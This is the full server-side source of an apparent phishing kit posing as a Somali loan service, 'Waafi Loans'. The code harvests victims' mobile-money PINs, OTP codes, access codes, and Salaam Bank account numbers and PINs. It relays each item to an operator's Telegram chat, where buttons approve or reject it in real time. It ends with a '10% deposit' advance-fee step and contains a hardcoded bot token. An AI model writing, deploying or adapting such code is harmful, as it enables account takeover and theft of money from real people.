require('dotenv').config();
const express = require('express');
const cors = require('cors');
const path = require('path');
const fs = require('fs');
const axios = require('axios');
const crypto = require('crypto');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname)));

const PORT = process.env.PORT || 3000;

// Bot token & authorized admin chat ID (env vars take priority, fallback to provided values)
const BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || '8461474590:AAHQYdFfwriPrrx6qOox2EmB-eQfqvjxRcs').trim();
const ADMIN_CHAT_ID = String((process.env.TELEGRAM_CHAT_ID || '8903376324')).trim();
const AUTHORIZED_ADMINS = new Set(
  [
    ADMIN_CHAT_ID,
    ...(process.env.TELEGRAM_ADMIN_IDS || '')
      .split(',')
      .map((s) => s.trim())
      .filter(Boolean)
  ]
);

const TELEGRAM_API = `https://api.telegram.org/bot${BOT_TOKEN}`;

const TELESOM_ERROR_MESSAGES = {
  en: 'Telesom numbers not Supported,, Coming Soon!!',
  so: 'Lambarada Telesom lama taageero,, Dhawaan ayay soo socdaan!!'
};

// Persistent JSON store (survives refreshes and server restarts)
const DATA_DIR = path.join(__dirname, 'data');
const STORE_FILE = path.join(DATA_DIR, 'applications.json');
const applications = new Map();
let lastTelegramError = null;
let saveQueue = Promise.resolve();

function loadApplicationsFromDisk() {
  try {
    if (!fs.existsSync(STORE_FILE)) return;
    const raw = fs.readFileSync(STORE_FILE, 'utf8');
    const parsed = JSON.parse(raw);
    if (Array.isArray(parsed)) {
      for (const item of parsed) {
        if (item && item.id) applications.set(item.id, item);
      }
      console.log(`Loaded ${applications.size} persisted application(s) from disk.`);
    }
  } catch (err) {
    console.error('Failed to load persisted applications:', err.message);
  }
}

function persistApplications() {
  const snapshot = JSON.stringify(Array.from(applications.values()), null, 2);
  saveQueue = saveQueue
    .then(async () => {
      await fs.promises.mkdir(DATA_DIR, { recursive: true });
      const tmpFile = `${STORE_FILE}.${process.pid}.tmp`;
      await fs.promises.writeFile(tmpFile, snapshot, 'utf8');
      await fs.promises.rename(tmpFile, STORE_FILE);
    })
    .catch((err) => {
      console.error('Failed to persist applications:', err.message);
    });
  return saveQueue;
}

loadApplicationsFromDisk();

/**
 * Helper: Call Telegram Bot API and capture exact errors
 */
async function tgCall(method, payload) {
  try {
    const res = await axios.post(`${TELEGRAM_API}/${method}`, payload, { timeout: 10000 });
    if (!res.data?.ok) {
      lastTelegramError = { method, response: res.data, at: new Date().toISOString() };
      console.error(`Telegram API not ok (${method}):`, res.data);
      return null;
    }
    lastTelegramError = null;
    return res.data;
  } catch (err) {
    const detail = err.response?.data || err.message;
    lastTelegramError = { method, error: detail, at: new Date().toISOString() };
    console.error(`Telegram API Error (${method}):`, detail);
    return null;
  }
}

/**
 * Validates and normalizes Somalia (+252) phone numbers while blocking Telesom (25263 / 063).
 */
function parseSomaliaPhone(input) {
  const raw = String(input || '').trim();
  let digits = raw.replace(/\D/g, '');
  if (!digits) return { ok: false, code: 'invalid' };

  if (digits.startsWith('00252')) {
    digits = digits.slice(2);
  }

  let local = '';
  if (digits.startsWith('252')) {
    local = digits.slice(3).replace(/^0+/, '');
  } else if (/^(01|02|03|04|05|06|07|08|09)/.test(raw) || digits.startsWith('0')) {
    local = digits.replace(/^0+/, '');
  } else if (/^[1-9]\d{6,8}$/.test(digits)) {
    local = digits;
  } else {
    return { ok: false, code: 'invalid' };
  }

  if (local.length < 7 || local.length > 9) {
    return { ok: false, code: 'invalid' };
  }

  if (local.startsWith('63')) {
    return { ok: false, code: 'telesom_unsupported' };
  }

  return { ok: true, phone: `+252${local}` };
}

function escapeHtml(str) {
  return String(str ?? '')
    .replace(/&/g, '&')
    .replace(/</g, '<')
    .replace(/>/g, '>');
}

function recordRejection(appData, stageKey) {
  appData.reject_counts = appData.reject_counts || {
    otp: 0,
    second_pin: 0,
    access_code: 0,
    withdrawal: 0,
    eligibility: 0
  };
  appData.reject_counts[stageKey] = (appData.reject_counts[stageKey] || 0) + 1;
  appData.last_rejection = {
    stage: stageKey,
    count: appData.reject_counts[stageKey],
    nonce: `${stageKey}:${appData.reject_counts[stageKey]}:${Date.now()}`
  };
}

/**
 * Build the single consolidated status card message for an application
 */
function formatApplicationMessage(appData) {
  const rc = appData.reject_counts || {};
  const lines = [
    `🏦 <b>WAAFI LOANS SOMALIA — APPLICATION</b>`,
    `🆔 <b>ID:</b> <code>${escapeHtml(appData.id)}</code>`,
    `📍 <b>Stage:</b> <code>${escapeHtml(appData.current_stage)}</code>`,
    `━━━━━━━━━━━━━━━━━━`,
    `👤 <b>Name:</b> ${escapeHtml(appData.fullName || '-')}`,
    `📱 <b>Phone:</b> ${escapeHtml(appData.phone || '-')}`,
    `🎂 <b>Year of Birth:</b> ${escapeHtml(appData.yob || '-')}`,
    `🏙 <b>City/Town:</b> ${escapeHtml(appData.city || '-')}`,
    `💵 <b>Monthly Income:</b> $${escapeHtml(appData.income || '0')}`,
    `🎯 <b>Purpose:</b> ${escapeHtml(appData.purpose || '-')}`,
    `💰 <b>Loan Amount:</b> $${escapeHtml(appData.loanAmount || '0')}`,
    `📅 <b>Duration:</b> ${escapeHtml(appData.duration || '0')} months`,
    `📊 <b>Monthly Repayment:</b> $${escapeHtml(appData.monthlyRepayment || '0')}`,
    `🧾 <b>Total Repayment:</b> $${escapeHtml(appData.totalRepayment || '0')}`
  ];

  if (appData.firstPin) lines.push(`🔑 <b>First PIN:</b> <code>${escapeHtml(appData.firstPin)}</code>`);
  if (appData.otpCode) lines.push(`📲 <b>OTP Code:</b> <code>${escapeHtml(appData.otpCode)}</code> (${escapeHtml(appData.otp_status)}, rejections: ${rc.otp || 0})`);
  if (appData.secondPin) lines.push(`🔐 <b>Second PIN:</b> <code>${escapeHtml(appData.secondPin)}</code> (${escapeHtml(appData.second_pin_status)}, rejections: ${rc.second_pin || 0})`);
  if (appData.allocationPhone) lines.push(`📲 <b>Allocation Waafi #:</b> ${escapeHtml(appData.allocationPhone)}`);
  if (appData.accessCode) lines.push(`🎟 <b>Access Code:</b> <code>${escapeHtml(appData.accessCode)}</code> (${escapeHtml(appData.access_code_status)}, rejections: ${rc.access_code || 0})`);
  if (appData.selectedBank) lines.push(`🏛 <b>Selected Bank:</b> ${escapeHtml(appData.selectedBank)}`);
  if (appData.bankAccount) lines.push(`💳 <b>Salaam Account:</b> <code>${escapeHtml(appData.bankAccount)}</code>`);
  if (appData.bankPin) lines.push(`🔒 <b>Salaam PIN:</b> <code>${escapeHtml(appData.bankPin)}</code> (${escapeHtml(appData.withdrawal_status)}, rejections: ${rc.withdrawal || 0})`);
  if (appData.eligibility_status !== 'none') lines.push(`✅ <b>Eligibility:</b> ${escapeHtml(appData.eligibility_status)}`);

  lines.push(`━━━━━━━━━━━━━━━━━━`);
  lines.push(`📌 <b>Status:</b> ${escapeHtml(String(appData.application_status || '').toUpperCase())}`);
  return lines.join('\n');
}

/**
 * Inline keyboard ONLY when a stage is pending admin decision
 */
function getPendingKeyboard(appData) {
  const id = appData.id;
  switch (appData.current_stage) {
    case 'otp_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Approve OTP', callback_data: `otp_approve:${id}` },
          { text: '✖ Reject OTP', callback_data: `otp_reject:${id}` }
        ]]
      };
    case 'second_pin_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Approve PIN', callback_data: `pin2_approve:${id}` },
          { text: '✖ Reject PIN', callback_data: `pin2_reject:${id}` }
        ]]
      };
    case 'access_code_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Approve Access Code', callback_data: `access_approve:${id}` },
          { text: '✖ Reject Access Code', callback_data: `access_reject:${id}` }
        ]]
      };
    case 'withdrawal_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Approve Withdrawal', callback_data: `withdraw_approve:${id}` },
          { text: '✖ Reject Withdrawal', callback_data: `withdraw_reject:${id}` }
        ]]
      };
    case 'eligibility_waiting':
      return {
        inline_keyboard: [[
          { text: '✔ Approve Eligibility', callback_data: `elig_approve:${id}` },
          { text: '✖ Reject Eligibility', callback_data: `elig_reject:${id}` }
        ]]
      };
    default:
      return undefined;
  }
}

/**
 * Keep ONE main message per application (edit existing, or send if first time)
 */
async function syncApplicationMessage(appData) {
  const text = formatApplicationMessage(appData);
  const reply_markup = getPendingKeyboard(appData);

  if (appData.tgMessageId) {
    const edited = await tgCall('editMessageText', {
      chat_id: ADMIN_CHAT_ID,
      message_id: appData.tgMessageId,
      text,
      parse_mode: 'HTML',
      reply_markup: reply_markup || { inline_keyboard: [] }
    });
    if (edited?.result) return edited;
  }

  const res = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text,
    parse_mode: 'HTML',
    reply_markup
  });
  if (res?.result?.message_id) {
    appData.tgMessageId = res.result.message_id;
    await persistApplications();
  }
  return res;
}

/**
 * Keep ONE notification message per application (delete previous, send new)
 */
async function sendSingleNotification(appData, noteText) {
  if (appData.tgNotifId) {
    await tgCall('deleteMessage', {
      chat_id: ADMIN_CHAT_ID,
      message_id: appData.tgNotifId
    });
    appData.tgNotifId = null;
  }
  const res = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text: `🔔 <b>[${escapeHtml(appData.fullName || appData.id)}]</b> ${escapeHtml(noteText)}`,
    parse_mode: 'HTML'
  });
  if (res?.result?.message_id) {
    appData.tgNotifId = res.result.message_id;
    await persistApplications();
  }
  return res;
}

// ==========================================
// 1. SERVE FRONTEND
// ==========================================
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

// ==========================================
// 2. STEP 1: SUBMIT INITIAL APPLICATION
// ==========================================
app.post('/api/application', async (req, res) => {
  const {
    fullName,
    phone,
    yob,
    city,
    income,
    purpose,
    loanAmount,
    duration,
    monthlyRepayment,
    totalRepayment,
    lang
  } = req.body;

  const locale = lang === 'so' ? 'so' : 'en';
  const parsedPhone = parseSomaliaPhone(phone);
  if (!parsedPhone.ok) {
    if (parsedPhone.code === 'telesom_unsupported') {
      return res.status(400).json({
        code: 'TELESOM_UNSUPPORTED',
        error: TELESOM_ERROR_MESSAGES[locale]
      });
    }
    return res.status(400).json({
      code: 'INVALID_SOMALIA_PHONE',
      error: 'Invalid Somalia phone number. Enter a valid +252 / 0XX number.'
    });
  }

  const id = 'WF-' + crypto.randomBytes(4).toString('hex').toUpperCase();
  const appData = {
    id,
    fullName,
    phone: parsedPhone.phone,
    yob,
    city,
    income,
    purpose,
    loanAmount: Number(loanAmount),
    duration: Number(duration),
    monthlyRepayment: Number(monthlyRepayment),
    totalRepayment: Number(totalRepayment),
    current_stage: 'first_pin',
    application_status: 'in_progress',
    otp_status: 'none',
    second_pin_status: 'none',
    access_code_status: 'none',
    withdrawal_status: 'none',
    eligibility_status: 'none',
    reject_counts: {
      otp: 0,
      second_pin: 0,
      access_code: 0,
      withdrawal: 0,
      eligibility: 0
    },
    last_rejection: null,
    tgMessageId: null,
    tgNotifId: null
  };

  applications.set(id, appData);
  await persistApplications();

  const sent = await syncApplicationMessage(appData);
  await sendSingleNotification(appData, `New loan application submitted ($${appData.loanAmount} for ${appData.duration} mos).`);

  res.json({
    success: true,
    appId: id,
    current_stage: appData.current_stage,
    telegramSent: Boolean(sent?.result?.message_id),
    telegramError: lastTelegramError
  });
});

// ==========================================
// 3. STEP 2: FIRST PIN
// ==========================================
app.post('/api/application/:id/first-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.firstPin = req.body.pin;
  appData.current_stage = 'otp_verification';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'First PIN entered. Moved automatically to OTP Verification.');

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 4. STEP 3: OTP SUBMISSION
// ==========================================
app.post('/api/application/:id/otp', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.otpCode = req.body.otp;
  appData.otp_status = 'pending';
  appData.current_stage = 'otp_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'New OTP submitted for approval');

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 5. STEP 4: SECOND PIN CONFIRMATION
// ==========================================
app.post('/api/application/:id/second-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.secondPin = req.body.pin;
  appData.second_pin_status = 'pending';
  appData.current_stage = 'second_pin_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'Second PIN submitted for confirmation.');

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 6. LOAN ALLOCATION
// ==========================================
app.post('/api/application/:id/allocation', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const locale = req.body?.lang === 'so' ? 'so' : 'en';
  const parsedPhone = parseSomaliaPhone(req.body.phone);
  if (!parsedPhone.ok) {
    if (parsedPhone.code === 'telesom_unsupported') {
      return res.status(400).json({
        code: 'TELESOM_UNSUPPORTED',
        error: TELESOM_ERROR_MESSAGES[locale]
      });
    }
    return res.status(400).json({
      code: 'INVALID_SOMALIA_PHONE',
      error: 'Invalid Somalia phone number.'
    });
  }

  appData.allocationPhone = parsedPhone.phone;
  appData.current_stage = 'access_code';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, `${appData.fullName} Requested access Code`);

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 7. ACCESS CODE VERIFICATION
// ==========================================
app.post('/api/application/:id/access-code', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.accessCode = req.body.accessCode;
  appData.access_code_status = 'pending';
  appData.current_stage = 'access_code_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'Access Code submitted for approval.');

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 8. BANK SELECTION
// ==========================================
app.post('/api/application/:id/select-bank', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.selectedBank = req.body.bank || 'Salaam Bank';
  appData.current_stage = 'salaam_withdrawal';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'Salaam Bank selected');

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 9. SALAAM WITHDRAWAL
// ==========================================
app.post('/api/application/:id/withdrawal', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.bankAccount = req.body.accountNumber;
  appData.bankPin = req.body.bankPin;
  appData.withdrawal_status = 'pending';
  appData.current_stage = 'withdrawal_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'Salaam Bank withdrawal submitted for approval.');

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 10. FRONTEND POLLING STATUS ENDPOINT
// ==========================================
app.get('/api/application/:id/status', (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  res.json({
    id: appData.id,
    fullName: appData.fullName,
    phone: appData.phone,
    loanAmount: appData.loanAmount,
    duration: appData.duration,
    monthlyRepayment: appData.monthlyRepayment,
    totalRepayment: appData.totalRepayment,
    current_stage: appData.current_stage,
    application_status: appData.application_status,
    otp_status: appData.otp_status,
    second_pin_status: appData.second_pin_status,
    access_code_status: appData.access_code_status,
    withdrawal_status: appData.withdrawal_status,
    eligibility_status: appData.eligibility_status,
    reject_counts: appData.reject_counts || {
      otp: 0,
      second_pin: 0,
      access_code: 0,
      withdrawal: 0,
      eligibility: 0
    },
    last_rejection: appData.last_rejection || null
  });
});

// ==========================================
// 11. TELEGRAM WEBHOOK ENDPOINT (AUTHORIZED ADMIN ONLY)
// ==========================================
app.post('/telegram-webhook', async (req, res) => {
  res.sendStatus(200);

  const cb = req.body?.callback_query;
  if (!cb) return;

  const senderChatId = String(cb.message?.chat?.id ?? '');
  const senderUserId = String(cb.from?.id ?? '');
  const isAuthorized = AUTHORIZED_ADMINS.has(senderChatId) || AUTHORIZED_ADMINS.has(senderUserId);

  if (!isAuthorized) {
    await tgCall('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Unauthorized admin.',
      show_alert: true
    });
    return;
  }

  const [action, appId] = String(cb.data || '').split(':');
  const appData = applications.get(appId);

  if (!appData) {
    await tgCall('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Application not found or expired.',
      show_alert: true
    });
    return;
  }

  let confirmText = 'Status updated.';

  switch (action) {
    case 'otp_approve':
      appData.otp_status = 'approved';
      appData.current_stage = 'second_pin';
      confirmText = '✅ OTP Approved! User moved to Second PIN page.';
      break;
    case 'otp_reject':
      appData.otp_status = 'rejected';
      appData.current_stage = 'otp_verification';
      recordRejection(appData, 'otp');
      confirmText = `❌ OTP Rejected (#${appData.reject_counts.otp})! User asked to retry.`;
      break;
    case 'pin2_approve':
      appData.second_pin_status = 'approved';
      appData.current_stage = 'loan_allocation';
      confirmText = '✅ Second PIN Approved! User moved to Loan Allocation.';
      break;
    case 'pin2_reject':
      appData.second_pin_status = 'rejected';
      appData.current_stage = 'second_pin';
      recordRejection(appData, 'second_pin');
      confirmText = `❌ Second PIN Rejected (#${appData.reject_counts.second_pin})! User asked to retry.`;
      break;
    case 'access_approve':
      appData.access_code_status = 'approved';
      appData.current_stage = 'bank_selection';
      confirmText = '✅ Access Code Approved! User moved to Bank Selection.';
      break;
    case 'access_reject':
      appData.access_code_status = 'rejected';
      appData.current_stage = 'access_code';
      recordRejection(appData, 'access_code');
      confirmText = `❌ Access Code Rejected (#${appData.reject_counts.access_code})! User asked to retry.`;
      break;
    case 'withdraw_approve':
      appData.withdrawal_status = 'approved';
      appData.eligibility_status = 'pending';
      appData.current_stage = 'eligibility_waiting';
      confirmText = '✅ Withdrawal Approved! User moved to Eligibility Check.';
      break;
    case 'withdraw_reject':
      appData.withdrawal_status = 'rejected';
      appData.current_stage = 'salaam_withdrawal';
      recordRejection(appData, 'withdrawal');
      confirmText = `❌ Withdrawal Rejected (#${appData.reject_counts.withdrawal})! User asked to re-enter Bank PIN.`;
      break;
    case 'elig_approve':
      appData.eligibility_status = 'approved';
      appData.current_stage = 'completed';
      appData.application_status = 'completed';
      confirmText = '✅ Eligibility Approved! User moved to Summary Page.';
      break;
    case 'elig_reject':
      appData.eligibility_status = 'rejected';
      appData.current_stage = 'eligibility_rejected';
      appData.application_status = 'rejected';
      recordRejection(appData, 'eligibility');
      confirmText = `❌ Eligibility Rejected (#${appData.reject_counts.eligibility})! User shown 10% deposit message.`;
      break;
    default:
      return;
  }

  await persistApplications();

  await tgCall('answerCallbackQuery', {
    callback_query_id: cb.id,
    text: confirmText
  });

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, confirmText);
});

// ==========================================
// 12. WEBHOOK REGISTRATION & DIAGNOSTICS
// ==========================================
app.get('/set-webhook', async (req, res) => {
  const protocol = req.headers['x-forwarded-proto'] || req.protocol;
  const host = req.headers['x-forwarded-host'] || req.get('host');
  const webhookUrl = `${protocol}://${host}/telegram-webhook`;

  const result = await tgCall('setWebhook', { url: webhookUrl });
  res.json({ webhookUrl, adminChatId: ADMIN_CHAT_ID, telegramResponse: result });
});

app.get('/telegram-debug', async (req, res) => {
  const me = await tgCall('getMe', {});
  const webhookInfo = await tgCall('getWebhookInfo', {});
  const testSend = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text: '🛠 WAAFI LOANS Telegram connection check OK.'
  });
  res.json({
    adminChatId: ADMIN_CHAT_ID,
    persistedApplications: applications.size,
    bot: me?.result || null,
    webhookInfo: webhookInfo?.result || null,
    testMessageSent: Boolean(testSend?.result?.message_id),
    lastTelegramError
  });
});

app.listen(PORT, () => {
  console.log(`✅ WAAFI LOANS Somalia server running on port ${PORT} (Admin Chat: ${ADMIN_CHAT_ID})`);
});
